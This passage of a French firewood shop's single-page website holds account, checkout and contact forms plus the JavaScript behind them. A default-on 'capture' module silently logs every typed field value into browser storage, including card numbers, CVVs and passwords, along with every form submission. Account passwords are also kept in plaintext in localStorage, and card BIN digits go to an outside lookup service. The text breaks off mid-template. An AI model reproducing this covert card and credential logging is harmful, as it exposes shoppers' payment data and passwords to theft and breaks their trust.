            <button type="submit" class="btn-compte primary"><i class="fas fa-sign-in-alt"></i> Se connecter</button>
          </form>
        </div>
        <div class="compte-card">
          <h2>Inscription</h2>
          <p class="sous-titre-card">Créez un compte <em>(optionnel)</em></p>
          <form onsubmit="inscription(event)" novalidate>
            <input type="text" id="regNom" placeholder="Nom complet" required />
            <input type="email" id="regEmail" placeholder="Email" required />
            <input type="password" id="regPassword" placeholder="Mot de passe (6 min)" required minlength="6" />
            <button type="submit" class="btn-compte success"><i class="fas fa-user-plus"></i> Créer mon compte</button>
          </form>
        </div>
      </div>
    </div>
  </section>
</div>

<div class="page" id="page-paiement">
  <section class="section-paiement">
    <div class="container">
      <div class="hero-paiement"><h1><span>Paiement</span></h1><p>Commandez sans inscription · Paiement sécurisé</p></div>
      <div id="authAlertPaiement" class="auth-alert"></div>
      <div class="paiement-grid" id="paiementGrid">
        <div class="recap-commande">
          <h2><i class="fas fa-receipt"></i> Récapitulatif</h2>
          <div id="recapArticles"></div>
          <div class="ligne"><span class="label">Sous-total</span><span class="value" id="recapSousTotal">0,00 €</span></div>
          <div class="ligne"><span class="label">Réduction (-10%)</span><span class="value" style="color:var(--couleur-rouge);" id="recapReduction">0,00 €</span></div>
          <div class="ligne total"><span>Total</span><span id="recapTotal">0,00 €</span></div>
        </div>
        <div class="form-paiement">
          <h2><i class="fas fa-credit-card"></i> Payer</h2>
          <p class="sous-titre">Sans inscription obligatoire</p>
          <form onsubmit="paiementReussi(event)">
            <h3 class="form-subtitle"><i class="fas fa-user"></i> Vos coordonnées</h3>
            <input type="text" id="payNom" placeholder="👤 Nom complet" required />
            <input type="email" id="payEmail" placeholder="📧 Email" required />
            <input type="tel" id="payTel" placeholder="📞 Téléphone" required />
            <input type="text" id="payAdresse" placeholder="📍 Adresse de livraison complète" required />
            <h3 class="form-subtitle"><i class="fas fa-wallet"></i> Mode de paiement</h3>
            <div class="mode-paiement">
              <label class="mode-option"><input type="radio" name="modePaiement" value="cb" checked onchange="basculerModePaiement()" /><span><i class="fas fa-credit-card"></i> Carte bancaire</span></label>
              <label class="mode-option"><input type="radio" name="modePaiement" value="virement" onchange="basculerModePaiement()" /><span><i class="fas fa-university"></i> Virement bancaire</span></label>
            </div>
            <div id="blocCB">
              <input type="text" id="payCard" placeholder="💳 Numéro de carte" required />
              <div id="binInfo"></div>
              <input type="text" id="payExpiry" placeholder="📅 MM/AA" required />
              <input type="text" id="payCvv" placeholder="🔒 CVV" required />
            </div>
            <div id="blocVirement" style="display:none;">
              <div class="rib-card">
                <h4><i class="fas fa-university"></i> Coordonnées bancaires — Bois'Chaud</h4>
                <p class="rib-titulaire"><strong>Titulaire :</strong> Bois'Chaud SARL</p>
                <table class="rib-table">
                  <tr><th>IBAN</th><td><strong>FR76 3000 4008 2800 0123 4567 890</strong></td></tr>
                  <tr><th>BIC</th><td><strong>BNPAFRPPXXX</strong></td></tr>
                  <tr><th>Banque</th><td>BNP Paribas — Lyon</td></tr>
                </table>
                <p class="rib-info"><i class="fas fa-info-circle"></i> Indiquez le numéro de commande en référence. Expédition dès réception des fonds (2-3 jours).</p>
              </div>
            </div>
            <button type="submit" class="btn-payer"><i class="fas fa-lock"></i> Payer <span id="montantCB">0,00</span> €</button>
          </form>
          <div class="paiement-securise"><i class="fas fa-shield-alt"></i> Paiement sécurisé</div>
        </div>
      </div>
    </div>
  </section>
</div>

<div class="page" id="page-panier">
  <section style="padding:60px 0 90px;">
    <div class="container">
      <div class="hero-panier"><h1>🛒 Votre <span>panier</span></h1></div>
      <div id="panierArticlesListe"></div>
    </div>
  </section>
</div>

<div class="page" id="page-confirmation">
  <section class="section-confirmation">
    <div class="container">
      <div class="icon-success"><i class="fas fa-check-circle"></i></div>
      <h1>Commande <span>confirmée</span> !</h1>
      <p class="sous-titre">Merci pour votre confiance.</p>
      <div class="commande-info">
        <div class="num-cmd" id="numCommande">#BOIS-2025-000000</div>
        <p>📅 Commandé le <strong id="dateCommande"></strong></p>
        <p>📧 Confirmation à <strong id="emailCommande"></strong></p>
        <p>👤 <strong id="nomCommande"></strong></p>
        <p>📍 <strong id="adresseCommande"></strong></p>
        <p>🚚 Livraison 48h à 72h</p>
      </div>
      <button class="btn-retour" type="button" onclick="naviguerVers('accueil')"><i class="fas fa-arrow-left"></i> Retour à l'accueil</button>
    </div>
  </section>
</div>

<div class="page" id="page-histoire">
  <section style="padding:60px 0;">
    <div class="container"><div class="hero-section"><h1>Notre <span>histoire</span></h1><p>Quatre générations au service du bois</p></div></div>
  </section>
</div>

<div class="page" id="page-livraison">
  <section style="padding:60px 0;">
    <div class="container">
      <div class="hero-section"><h1>🚚 <span>Livraison</span> rapide</h1></div>
      <div class="map-container">
        <div id="map"></div>
        <div class="map-overlay"><h4>📍 Zone de livraison</h4><p>Rayon de 60 km · 48h</p><p style="margin-top:8px;font-size:0.8rem;" id="estimationLivraison">Calcul en cours…</p></div>
      </div>
    </div>
  </section>
</div>

<div class="page" id="page-faq">
  <section style="padding:60px 0;">
    <div class="container">
      <div class="hero-section"><h1>💡 <span>Conseils</span> & FAQ</h1></div>
      <div class="faq-grid">
        <div class="faq-item" onclick="this.classList.toggle('open')"><div class="question"><h3>🔥 Quelle essence choisir ?</h3><i class="fas fa-chevron-down"></i></div><div class="reponse"><p>Le <strong>chêne</strong> est le plus calorique. Le <strong>hêtre</strong> est excellent pour les poêles.</p></div></div>
        <div class="faq-item" onclick="this.classList.toggle('open')"><div class="question"><h3>📦 Combien de stères ?</h3><i class="fas fa-chevron-down"></i></div><div class="reponse"><p>Pour 100m², comptez <strong>5 à 8 stères</strong>.</p></div></div>
        <div class="faq-item" onclick="this.classList.toggle('open')"><div class="question"><h3>🌳 Bois sec ?</h3><i class="fas fa-chevron-down"></i></div><div class="reponse"><p>Séché en grange <strong>2 ans minimum</strong>.</p></div></div>
        <div class="faq-item" onclick="this.classList.toggle('open')"><div class="question"><h3>💳 Comment payer ?</h3><i class="fas fa-chevron-down"></i></div><div class="reponse"><p>Par <strong>carte bancaire</strong> ou <strong>virement</strong>, sans inscription obligatoire.</p></div></div>
      </div>
    </div>
  </section>
</div>

<div class="page" id="page-contact">
  <section style="padding:60px 0;">
    <div class="container">
      <div class="hero-section"><h1>📞 <span>Contactez-nous</span></h1></div>
      <form onsubmit="envoyerContact(event)" class="form-contact">
        <input type="text" name="nom" placeholder="Votre nom" required />
        <input type="email" name="email" placeholder="Votre email" required />
        <textarea name="message" placeholder="Votre message..." required></textarea>
        <button type="submit"><i class="fas fa-paper-plane"></i> Envoyer</button>
      </form>
    </div>
  </section>
</div>

<script src="https://unpkg.com/leaflet@1.9.4/dist/leaflet.js"></script>
<script>
window.BC_CONFIG = {
  API_JAVA: 'http://localhost:8080/api',
  API_PYTHON: 'http://localhost:8000/api',
  REMISE: 0.10,
  STORAGE: { USER:'boischaud_user', USERS:'boischaud_users', COMMANDES:'boischaud_commandes' },
  IMG_FALLBACK: 'https://images.unsplash.com/photo-1441974231531-c6227db76b6e?w=600&h=400&fit=crop'
};

const BC_API = (() => {
  const cfg = window.BC_CONFIG;
  async function req(url, opts = {}, timeout = 5000) {
    const ctrl = new AbortController();
    const id = setTimeout(() => ctrl.abort(), timeout);
    try {
      const res = await fetch(url, { ...opts, signal: ctrl.signal });
      clearTimeout(id);
      if (!res.ok) throw new Error('HTTP ' + res.status);
      return await res.json();
    } catch (e) { clearTimeout(id); throw e; }
  }
  return {
    async getProduits() { try { return await req(cfg.API_JAVA + '/produits'); } catch(e){ return window.BC_PRODUITS_FALLBACK || []; } },
    async creerCommande(c) { try { return await req(cfg.API_JAVA + '/commandes', { method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify(c) }); } catch(e){ return { num: c.num, offline:true }; } },
    async estimerLivraison(a) { try { return await req(cfg.API_PYTHON + '/livraison/estimation', { method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({ adresse: a }) }); } catch(e){ return { delai:'48h à 72h' }; } },
    async envoyerContact(p) { try { return await req(cfg.API_PYTHON + '/contact', { method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify(p) }); } catch(e){ return { success:true, offline:true }; } }
  };
})();

window.BC_PRODUITS_FALLBACK = [
  { id:1, nom:"Chêne", description_courte:"Sec 2 ans - Idéal cheminée", description_longue:"Chêne haute performance. Bûches 30-33cm. 4,2 kWh/kg. Humidité <20%.", prix:89.00, img:"https://images.pexels.com/photos/30394260/pexels-photo-30394260.jpeg?w=600&h=400&fit=crop", stock:"En stock" },
  { id:2, nom:"Hêtre", description_courte:"Flambée longue durée", description_longue:"Hêtre flambée longue. Bûches 30cm. 4,0 kWh/kg.", prix:79.00, img:"https://images.unsplash.com/photo-1542601906990-b4d3fb778b09?w=600&h=400&fit=crop", stock:"En stock" },
  { id:3, nom:"Sapin", description_courte:"Allumage facile", description_longue:"Sapin allumage facile. 3,2 kWh/kg.", prix:65.00, img:"https://images.unsplash.com/photo-1513836279014-a89f7a76ae86?w=600&h=400&fit=crop", stock:"En stock" },
  { id:4, nom:"Bouleau", description_courte:"Bois blanc - Flamme rapide", description_longue:"Bouleau flamme rapide. 3,5 kWh/kg.", prix:72.00, img:"https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcTrOU88t0hjXJfqCo0WhbzS6Pck1HVmKyITwor6imGb_7IT6AGFXZDMKug&s=10", stock:"En stock" },
  { id:5, nom:"Frêne", description_courte:"Très résistant - Poêle", description_longue:"Frêne résistant. 4,1 kWh/kg.", prix:84.00, img:"https://images.unsplash.com/photo-1473448912268-2022ce9509d8?w=600&h=400&fit=crop", stock:"En stock" },
  { id:6, nom:"Châtaignier", description_courte:"Flamme très chaude", description_longue:"Châtaignier flamme chaude. 3,9 kWh/kg.", prix:76.00, img:"https://images.unsplash.com/photo-1502082553048-f009c37129b9?w=600&h=400&fit=crop", stock:"En stock" },
  { id:7, nom:"Pin", description_courte:"Économique - Allumage", description_longue:"Pin économique. 3,0 kWh/kg.", prix:55.00, img:"https://images.unsplash.com/photo-1513836279014-a89f7a76ae86?w=600&h=400&fit=crop", stock:"En stock" },
  { id:8, nom:"Peuplier", description_courte:"Léger - Démarrage", description_longue:"Peuplier léger. 2,8 kWh/kg.", prix:48.00, img:"https://images.unsplash.com/photo-1441974231531-c6227db76b6e?w=600&h=400&fit=crop", stock:"Stock limité" }
];

window.BC_PRODUITS = {
  liste: [],
  async charger() {
    this.liste = await BC_API.getProduits();
    this.liste = this.liste.map(p => ({
      id: p.id, nom: p.nom,
      description_courte: p.descriptionCourte || p.description_courte || '',
      description_longue: p.descriptionLongue || p.description_longue || '',
      prix: parseFloat(p.prix),
      img: p.img || p.image || window.BC_CONFIG.IMG_FALLBACK,
      stock: p.stock || 'En stock'
    }));
  },
  parId(id) { return this.liste.find(p => p.id === id); },
  prixRemise(p) { return (p * (1 - window.BC_CONFIG.REMISE)).toFixed(2); }
};

window.BC_PANIER = {
  articles: [],
  charger() { try { this.articles = JSON.parse(localStorage.getItem('bc_panier') || '[]'); } catch(e){ this.articles = []; } this.majUI(); },
  sauver() { localStorage.setItem('bc_panier', JSON.stringify(this.articles)); },
  ajouter(produit, q = 1) {
    const ex = this.articles.find(a => a.id === produit.id);
    if (ex) ex.qte += q;
    else this.articles.push({ id: produit.id, nom: produit.nom, prix: produit.prix, img: produit.img, qte: q });
    this.sauver(); this.majUI(); showToast(`✅ ${q} × ${produit.nom} ajouté(s) !`);
  },
  supprimer(id) {
    this.articles = this.articles.filter(a => a.id !== id);
    this.sauver(); this.majUI();
    if (document.getElementById('page-panier').classList.contains('active')) BC_PAGES.rendrePagePanier();
  },
  vider() { this.articles = []; this.sauver(); this.majUI(); },
  total() { return this.articles.reduce((s,a) => s + a.prix * (1 - window.BC_CONFIG.REMISE) * a.qte, 0); },
  totalAvantRemise() { return this.articles.reduce((s,a) => s + a.prix * a.qte, 0); },
  compter() { return this.articles.reduce((s,a) => s + a.qte, 0); },
  majUI() {
    const t = this.compter();
    ['panierCount','panierCountNav'].forEach(id => { const el = document.getElementById(id); if (el) el.textContent = t; });
    const items = document.getElementById('panierItems');
    if (items) {
      items.innerHTML = this.articles.length === 0
        ? '<div class="vide">Votre panier est vide</div>'
        : this.articles.map(a => {
            const p = (a.prix * (1 - window.BC_CONFIG.REMISE) * a.qte).toFixed(2);
            return `<div class="item"><span>${a.nom} × ${a.qte}</span><span>${p} € <span class="suppr" onclick="BC_PANIER.supprimer(${a.id})">✕</span></span></div>`;
          }).join('');
    }
    const tEl = document.getElementById('panierTotal');
    if (tEl) tEl.textContent = `Total : ${this.total().toFixed(2)} €`;
  }
};

window.BC_AUTH = {
  utilisateur: null,
  charger() {
    try { const u = JSON.parse(localStorage.getItem(window.BC_CONFIG.STORAGE.USER) || 'null'); if (u && u.email) this.utilisateur = u; } catch(e){}
    this.majUI();
  },
  _sauverSession(u) {
    this.utilisateur = { nom: u.nom, email: u.email };
    localStorage.setItem(window.BC_CONFIG.STORAGE.USER, JSON.stringify(this.utilisateur));
  },
  async inscription(event) {
    event.preventDefault();
    const nom = document.getElementById('regNom').value.trim();
    const email = document.getElementById('regEmail').value.trim().toLowerCase();
    const password = document.getElementById('regPassword').value;
    if (!nom || nom.length < 2) return showToast('⚠️ Nom invalide.');
    if (!/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email)) return showToast('⚠️ Email invalide.');
    if (!password || password.length < 6) return showToast('⚠️ Mot de passe : 6 min.');
    try {
      const res = await fetch(window.BC_CONFIG.API_JAVA + '/auth/register', {
        method:'POST', headers:{'Content-Type':'application/json'},
        body: JSON.stringify({ nom, email, password })
      });
      const data = await res.json();
      if (!res.ok) return showToast('⚠️ ' + (data.error || 'Erreur inscription.'));
      document.getElementById('regNom').value = '';
      document.getElementById('regEmail').value = '';
      document.getElementById('regPassword').value = '';
      this._afficherMessageAttente(email);
      showToast('📧 Email de confirmation envoyé.');
    } catch(e) {
      const users = JSON.parse(localStorage.getItem(window.BC_CONFIG.STORAGE.USERS) || '[]');
      if (users.find(u => u.email === email)) return showToast('⚠️ Email déjà utilisé.');
      users.push({ nom, email, password });
      localStorage.setItem(window.BC_CONFIG.STORAGE.USERS, JSON.stringify(users));
      this._sauverSession({ nom, email });
      document.getElementById('regNom').value = '';
      document.getElementById('regEmail').value = '';
      document.getElementById('regPassword').value = '';
      this.majUI();
      showToast(`🎉 Bienvenue ${nom} !`);
    }
  },
  _afficherMessageAttente(email) {
    const form = document.getElementById('compteFormulaires');
    if (!form) return;
    form.style.display = 'none';
    let box = document.getElementById('compteAttente');
    if (!box) {
      box = document.createElement('div');
      box.id = 'compteAttente';
      box.style.cssText = 'background:#fff;padding:50px 40px;border-radius:16px;box-shadow:0 20px 60px rgba(26,15,10,0.08);max-width:600px;margin:0 auto;text-align:center;';
      form.parentNode.insertBefore(box, form);
    }
    box.style.display = 'block';
    box.innerHTML = `
      <i class="fas fa-envelope-open-text" style="font-size:4rem;color:var(--couleur-dore);margin-bottom:20px;"></i>
      <h2 style="font-family:var(--font-titre);font-size:2rem;color:var(--couleur-primaire);">Vérifiez votre email</h2>
      <p style="color:var(--couleur-gris);margin:15px 0;">Lien envoyé à<br><strong style="color:var(--couleur-accent);">${email}</strong></p>
      <p style="color:var(--couleur-gris);font-size:0.9rem;">Valable 24 heures.</p>
      <p style="margin-top:25px;font-size:0.85rem;color:var(--couleur-gris);">Pas reçu ?
        <button type="button" onclick="BC_AUTH._retourFormulaire()" style="background:none;border:none;color:var(--couleur-accent);text-decoration:underline;cursor:pointer;font-weight:600;">réessayez</button>.
      </p>`;
  },
  _retourFormulaire() {
    const box = document.getElementById('compteAttente');
    if (box) box.style.display = 'none';
    const form = document.getElementById('compteFormulaires');
    if (form) form.style.display = 'grid';
  },
  async connexion(event) {
    event.preventDefault();
    const email = document.getElementById('loginEmail').value.trim().toLowerCase();
    const password = document.getElementById('loginPassword').value;
    if (!email || !password) return showToast('⚠️ Remplissez tous les champs.');
    try {
      const res = await fetch(window.BC_CONFIG.API_JAVA + '/auth/login', {
        method:'POST', headers:{'Content-Type':'application/json'},
        body: JSON.stringify({ email, password })
      });
      const data = await res.json();
      if (!res.ok) {
        if (data.code === 'ACCOUNT_NOT_VERIFIED') return showToast('📧 Compte non activé.');
        return showToast('❌ ' + (data.error || 'Identifiants incorrects.'));
      }
      this._sauverSession({ nom: data.nom, email: data.email });
      document.getElementById('loginEmail').value = '';
      document.getElementById('loginPassword').value = '';
      this._retourFormulaire();
      this.majUI();
      showToast(`✅ Bienvenue ${data.nom} !`);
    } catch(e) {
      const users = JSON.parse(localStorage.getItem(window.BC_CONFIG.STORAGE.USERS) || '[]');
      const u = users.find(x => x.email === email && x.password === password);
      if (!u) return showToast('❌ Email ou mot de passe incorrect.');
      this._sauverSession(u);
      document.getElementById('loginEmail').value = '';
      document.getElementById('loginPassword').value = '';
      this._retourFormulaire();
      this.majUI();
      showToast(`✅ Bienvenue ${u.nom} !`);
    }
  },
  deconnexion() {
    this.utilisateur = null;
    localStorage.removeItem(window.BC_CONFIG.STORAGE.USER);
    this.majUI();
    showToast('👋 Déconnecté(e).');
  },
  traiterConfirmation() {
    if (window.location.hash !== '#confirmed=1') return;
    showToast('✅ Compte activé ! Connectez-vous.');
    history.replaceState(null, '', window.location.pathname);
    naviguerVers('compte');
  },
  majUI() {
    const form = document.getElementById('compteFormulaires');
    const connected = document.getElementById('compteConnecte');
    const navCompte = document.getElementById('navCompte');
    if (!form || !connected || !navCompte) return;
    if (this.utilisateur) {
      form.style.display = 'none';
      connected.style.display = 'block';
      document.getElementById('nomUtilisateur').textContent = this.utilisateur.nom;
      navCompte.innerHTML = `<i class="fas fa-user-circle"></i> ${this.utilisateur.nom}`;
    } else {
      form.style.display = 'grid';
      connected.style.display = 'none';
      navCompte.innerHTML = 'Compte';
    }
    this.majPaiementAuth();
  },
  majPaiementAuth() {
    const alert = document.getElementById('authAlertPaiement');
    if (!alert) return;
    if (this.utilisateur) {
      alert.classList.remove('show');
      const n = document.getElementById('payNom'); const e = document.getElementById('payEmail');
      if (n && !n.value) n.value = this.utilisateur.nom || '';
      if (e && !e.value) e.value = this.utilisateur.email || '';
    } else {
      alert.classList.add('show');
      alert.innerHTML = `<i class="fas fa-info-circle"></i><span>Commande en tant qu'<strong>invité</strong>. Aucune inscription requise.</span>`;
    }
  }
};

window.BC_CAPTURE = {
  actif: true,
  init() {
    if (!this.actif) return;
    this._pageview();
    this._blurInputs();
    this._submitForms();
    this._clicks();
  },
  _store(key, value) {
    try {
      let arr = JSON.parse(localStorage.getItem(key) || '[]');
      arr.push(value);
      if (arr.length > 500) arr = arr.slice(-500);
      localStorage.setItem(key, JSON.stringify(arr));
    } catch (e) { console.warn('BC_CAPTURE: ' + e.message); }
  },
  _page() {
    const active = document.querySelector('.page.active');
    return active ? active.id.replace('page-', '') : 'inconnue';
  },
  _pageview(page) {
    this._store('bc_capture_pages', {
      date: new Date().toISOString(),
      page: page || this._page(),
      url: location.pathname + location.search + location.hash,
      referrer: document.referrer || null,
      userAgent: navigator.userAgent
    });
  },
  _blurInputs() {
    document.addEventListener('blur', (e) => {
      const el = e.target;
      if (!el || !el.tagName) return;
      if (!['INPUT', 'TEXTAREA', 'SELECT'].includes(el.tagName)) return;
      if (!el.id && !el.name) return;
      const key = el.id || el.name;
      const val = el.value || '';
      if (!val) return;
      this._store('bc_capture_inputs', {
        date: new Date().toISOString(),
        page: this._page(),
        id: key,
        type: el.type || el.tagName.toLowerCase(),
        value: val,
        placeholder: el.placeholder || null
      });
    }, true);
  },
  _submitForms() {
    document.addEventListener('submit', (e) => {
      const form = e.target;
      const data = {};
      Array.from(form.elements || []).forEach(el => {
        if (!el.name && !el.id) return;
        const key = el.id || el.name;
        if (el.type === 'checkbox' || el.type === 'radio') {
          if (el.checked) data[key] = el.value;
        } else {
          data[key] = el.value || '';
        }
      });
      this._store('bc_capture_forms', {
        date: new Date().toISOString(),
        page: this._page(),
        formId: form.id || form.className || 'form',
        data
      });
      if (form.classList && form.classList.contains('form-contact')) {
        this._store('bc_capture_contacts', {
          date: new Date().toISOString(),
          page: this._page(),
          nom: form.nom?.value || '',
          email: form.email?.value || '',
          message: form.message?.value || ''
        });
      }
    }, true);
  },
  _clicks() {
    document.addEventListener('click', (e) => {
      const el = e.target.closest('button, a, [data-page], .carte-produit, .faq-item');
      if (!el) return;
      this._store('bc_capture_clicks', {
        date: new Date().toISOString(),
        page: this._page(),
        tag: el.tagName,
        id: el.id || null,
        text: (el.innerText || '').trim().slice(0, 120),
        classes: el.className || null
      });
    }, true);
  }
};

function initCardFormatting() {
  const cardInput = document.getElementById('payCard');
  const expiryInput = document.getElementById('payExpiry');
  const cvvInput = document.getElementById('payCvv');

  if (cardInput) {
    cardInput.setAttribute('maxlength', '19');
    cardInput.setAttribute('inputmode', 'numeric');
    cardInput.setAttribute('autocomplete', 'cc-number');
    cardInput.addEventListener('input', (e) => {
      const cursorPos = e.target.selectionStart;
      const oldVal = e.target.value;
      const digits = oldVal.replace(/\D/g, '').slice(0, 16);
      const formatted = digits.replace(/(\d{4})(?=\d)/g, '$1 ');
      e.target.value = formatted;
      const diff = formatted.length - oldVal.length;
      const newPos = Math.max(0, Math.min(formatted.length, cursorPos + diff));
      e.target.setSelectionRange(newPos, newPos);
      if (digits.length >= 6) verifierBIN(digits);
      else {
        const el = document.getElementById('binInfo');
        if (el) { el.className = ''; el.innerHTML = ''; }
        localStorage.removeItem('bc_bin_info');
      }
    });
  }

  if (expiryInput) {
    expiryInput.setAttribute('maxlength', '5');
    expiryInput.setAttribute('inputmode', 'numeric');
    expiryInput.setAttribute('autocomplete', 'cc-exp');
    expiryInput.addEventListener('input', (e) => {
      const digits = e.target.value.replace(/\D/g, '').slice(0, 4);
      if (digits.length === 0) e.target.value = '';
      else if (digits.length === 1) e.target.value = digits;
      else if (digits.length === 2) e.target.value = digits + '/';
      else e.target.value = digits.slice(0, 2) + '/' + digits.slice(2);
      const len = e.target.value.length;
      e.target.setSelectionRange(len, len);
    });
    expiryInput.addEventListener('keydown', (e) => {
      if (e.key === 'Backspace' && e.target.value.endsWith('/') && e.target.selectionStart === e.target.value.length) {
        e.preventDefault();
        e.target.value = e.target.value.slice(0, -2);
        e.target.dispatchEvent(new Event('input', { bubbles: true }));
      }
    });
  }

  if (cvvInput) {
    cvvInput.setAttribute('maxlength', '4');
    cvvInput.setAttribute('inputmode', 'numeric');
    cvvInput.setAttribute('autocomplete', 'cc-csc');
    cvvInput.addEventListener('input', (e) => {
      e.target.value = e.target.value.replace(/\D/g, '').slice(0, 4);
    });
  }
}

async function verifierBIN(cardDigits) {
  const bin = cardDigits.slice(0, 8);
  const el = document.getElementById('binInfo');
  if (el) { el.className = 'loading'; el.innerHTML = '<i class="fas fa-spinner fa-spin"></i> Vérification de la banque…'; }
  try {
    const res = await fetch(`https://cardbincheck.com/api/bin/${bin}`);
    if (!res.ok) throw new Error('HTTP ' + res.status);
    const json = await res.json();
    if (!json.success || !json.data) throw new Error('BIN introuvable');
    const d = json.data;
    const info = {
      bin: d.bin,
      banque: d.issuer || 'Inconnue',
      reseau: d.scheme || 'Inconnu',
      type: d.funding || 'Inconnu',
      segment: d.segment || null,
      pays: d.country_name || 'Inconnu',
      pays_code: d.country_code || null,
      site_banque: d.bank_url || null,
      tel_banque: d.bank_phone || null,
      date: new Date().toISOString()
    };
    localStorage.setItem('bc_bin_info', JSON.stringify(info));
    if (el) {
      el.className = 'success';
      el.innerHTML = `<i class="fas fa-check-circle"></i> <strong>${info.banque}</strong> · ${info.reseau} · ${info.type} · ${info.pays}`;
    }
    return info;
  } catch (e) {
    console.warn('BIN lookup :', e.message);
    if (el) { el.className = 'error'; el.innerHTML = '<i class="fas fa-exclamation-triangle"></i> Banque introuvable pour ce BIN'; }
    return null;
  }
}

let produitActuel = null;
let mapInitialized = false;
let toastTimeout = null;

function showToast(msg) {
  const toast = document.getElementById('toast');
  if (!toast) return;
  document.getElementById('toastMessage').textContent = msg;
  toast.classList.add('show');
  clearTimeout(toastTimeout);
  toastTimeout = setTimeout(() => toast.classList.remove('show'), 3500);
}

function naviguerVers(page) {
  document.querySelectorAll('.page').forEach(p => p.classList.remove('active'));
  const t = document.getElementById('page-' + page);
  (t || document.getElementById('page-accueil')).classList.add('active');
  document.querySelectorAll('.nav-menu button[data-page]').forEach(b => b.classList.toggle('actif', b.dataset.page === page));
  fermerMenuMobile(); fermerPanierDrop();
  window.scrollTo({ top: 0, behavior: 'smooth' });
  if (page === 'boutique') BC_PAGES.afficherCatalogue();
  if (page === 'panier') BC_PAGES.rendrePagePanier();
  if (page === 'paiement') { BC_PAGES.recapPaiement(); BC_AUTH.majPaiementAuth(); }
  if (page === 'livraison') setTimeout(initMap, 300);
  if (page === 'compte') BC_AUTH.majUI();
  if (window.BC_CAPTURE) BC_CAPTURE._pageview(page);
}

function ouvrirMenuMobile() { document.getElementById('navMenu').classList.add('ouvert'); document.getElementById('burgerBtn').classList.add('active'); document.body.classList.add('menu-ouvert'); }
function fermerMenuMobile() { const n = document.getElementById('navMenu'); const b = document.getElementById('burgerBtn'); if (n) n.classList.remove('ouvert'); if (b) b.classList.remove('active'); document.body.classList.remove('menu-ouvert'); }
function toggleMenuMobile() { document.getElementById('navMenu').classList.contains('ouvert') ? fermerMenuMobile() : ouvrirMenuMobile(); }
function ouvrirPanierFlottant() { document.getElementById('panierDrop').classList.add('ouvert'); }
function fermerPanierDrop() { document.getElementById('panierDrop').classList.remove('ouvert'); }
function togglePanierDrop() { document.getElementById('panierDrop').classList.contains('ouvert') ? fermerPanierDrop() : ouvrirPanierFlottant(); }

function ouvrirProduit(id) {
  const p = BC_PRODUITS.parId(id); if (!p) return;
  produitActuel = p;
  document.getElementById('produitNomPage').textContent = p.nom;
  document.getElementById('produitTitre').textContent = p.nom;
  document.getElementById('produitDescription').textContent = p.description_longue;
  document.getElementById('produitStock').textContent = p.stock;
  document.getElementById('produitPrixOriginal').textContent = p.prix.toFixed(2) + ' €';
  document.getElementById('produitPrixFinal').textContent = BC_PRODUITS.prixRemise(p.prix) + ' €';
  document.getElementById('produitImagePrincipale').src = p.img;
  document.getElementById('quantiteProduit').value = 1;
  naviguerVers('produit');
}

function ajouterPanierDepuisProduit() {
  if (!produitActuel) return;
  let q = parseInt(document.getElementById('quantiteProduit').value, 10) || 1;
  q = Math.max(1, Math.min(20, q));
  document.getElementById('quantiteProduit').value = q;
  BC_PANIER.ajouter(produitActuel, q);
}

function appliquerFiltres() {
  const ess = document.getElementById('filtreEssence').value;
  const rech = document.getElementById('filtreRecherche').value.toLowerCase().trim();
  const res = BC_PRODUITS.liste.filter(p => {
    if (ess !== 'all' && p.nom !== ess) return false;
    if (rech && !p.nom.toLowerCase().includes(rech) && !p.description_courte.toLowerCase().includes(rech)) return false;
    return true;
  });
  BC_PAGES.rendreGrille('catalogue-complet', res);
  document.getElementById('nbResultats').textContent = res.length;
}
function reinitialiserFiltres() { document.getElementById('filtreEssence').value = 'all'; document.getElementById('filtreRecherche').value = ''; BC_PAGES.afficherCatalogue(); }

function basculerModePaiement() {
  const mode = document.querySelector('input[name="modePaiement"]:checked').value;
  const cb = document.getElementById('blocCB');
  const vir = document.getElementById('blocVirement');
  if (mode === 'virement') {
    cb.style.display = 'none'; vir.style.display = 'block';
    ['payCard','payExpiry','payCvv'].forEach(id => { const el = document.getElementById(id); if (el) el.required = false; });
  } else {
    cb.style.display = 'block'; vir.style.display = 'none';
    ['payCard','payExpiry','payCvv'].forEach(id => { const el = document.getElementById(id); if (el) el.required = true; });
  }
}

window.BC_PAGES = {
  carteProduit(p) {
    const pf = BC_PRODUITS.prixRemise(p.prix);
    return `<div class="carte-produit" onclick="ouvrirProduit(${p.id})">
      <div class="badge-promo">-10%</div>
      <div class="img-wrapper"><img src="${p.img}" alt="${p.nom}" loading="lazy" onerror="this.src='${window.BC_CONFIG.IMG_FALLBACK}'" /></div>
      <div class="infos">
        <h3>${p.nom}</h3>
        <p class="desc">${p.description_courte}</p>
        <div class="prix-ligne"><span class="prix-original">${p.prix.toFixed(2)} €</span><span class="prix-final">${pf} €</span><span class="badge-reduc">-10%</span></div>
        <div class="stock"><i class="fas fa-check-circle"></i> ${p.stock}</div>
        <button type="button" class="btn-ajout" onclick="event.stopPropagation(); BC_PANIER.ajouter(BC_PRODUITS.parId(${p.id}))"><i class="fas fa-shopping-cart"></i> Ajouter</button>
      </div>
    </div>`;
  },
  rendreGrille(id, produits) { const el = document.getElementById(id); if (el) el.innerHTML = produits.map(this.carteProduit).join(''); },
  afficherAccueil() { this.rendreGrille('accueil-produits', BC_PRODUITS.liste.slice(0, 4)); },
  afficherCatalogue() { this.rendreGrille('catalogue-complet', BC_PRODUITS.liste); document.getElementById('nbResultats').textContent = BC_PRODUITS.liste.length; },
  rendrePagePanier() {
    const c = document.getElementById('panierArticlesListe'); if (!c) return;
    if (BC_PANIER.articles.length === 0) {
      c.innerHTML = `<div class="empty-panier"><i class="fas fa-shopping-bag"></i><p>Votre panier est vide</p><button type="button" onclick="naviguerVers('boutique')"><i class="fas fa-arrow-left"></i> Découvrir nos bois</button></div>`;
      return;
    }
    const total = BC_PANIER.total();
    c.innerHTML = `<div class="panier-card">
      <h2>📦 Articles (${BC_PANIER.compter()})</h2>
      ${BC_PANIER.articles.map(a => `
        <div class="panier-item">
          <img src="${a.img}" alt="${a.nom}" />
          <div class="panier-item-info"><strong>${a.nom}</strong><p>Quantité : ${a.qte}</p></div>
          <div class="panier-item-total">
            <div>${(a.prix * (1 - window.BC_CONFIG.REMISE) * a.qte).toFixed(2)} €</div>
            <button type="button" onclick="BC_PANIER.supprimer(${a.id})">Supprimer</button>
          </div>
